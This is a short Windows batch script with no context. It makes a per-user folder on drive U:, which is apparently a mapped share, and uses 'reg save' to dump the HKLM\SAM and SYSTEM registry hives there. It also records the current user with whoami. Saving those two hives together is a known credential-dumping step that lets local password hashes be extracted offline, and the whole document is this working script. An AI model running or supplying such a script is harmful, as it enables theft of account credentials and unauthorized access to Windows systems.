md U:\%username%
U:
cd %username%
reg save HKLM\sam .\sam.save
reg save HKLM\system .\system.save
whoami > .\usuarios.txt
exit
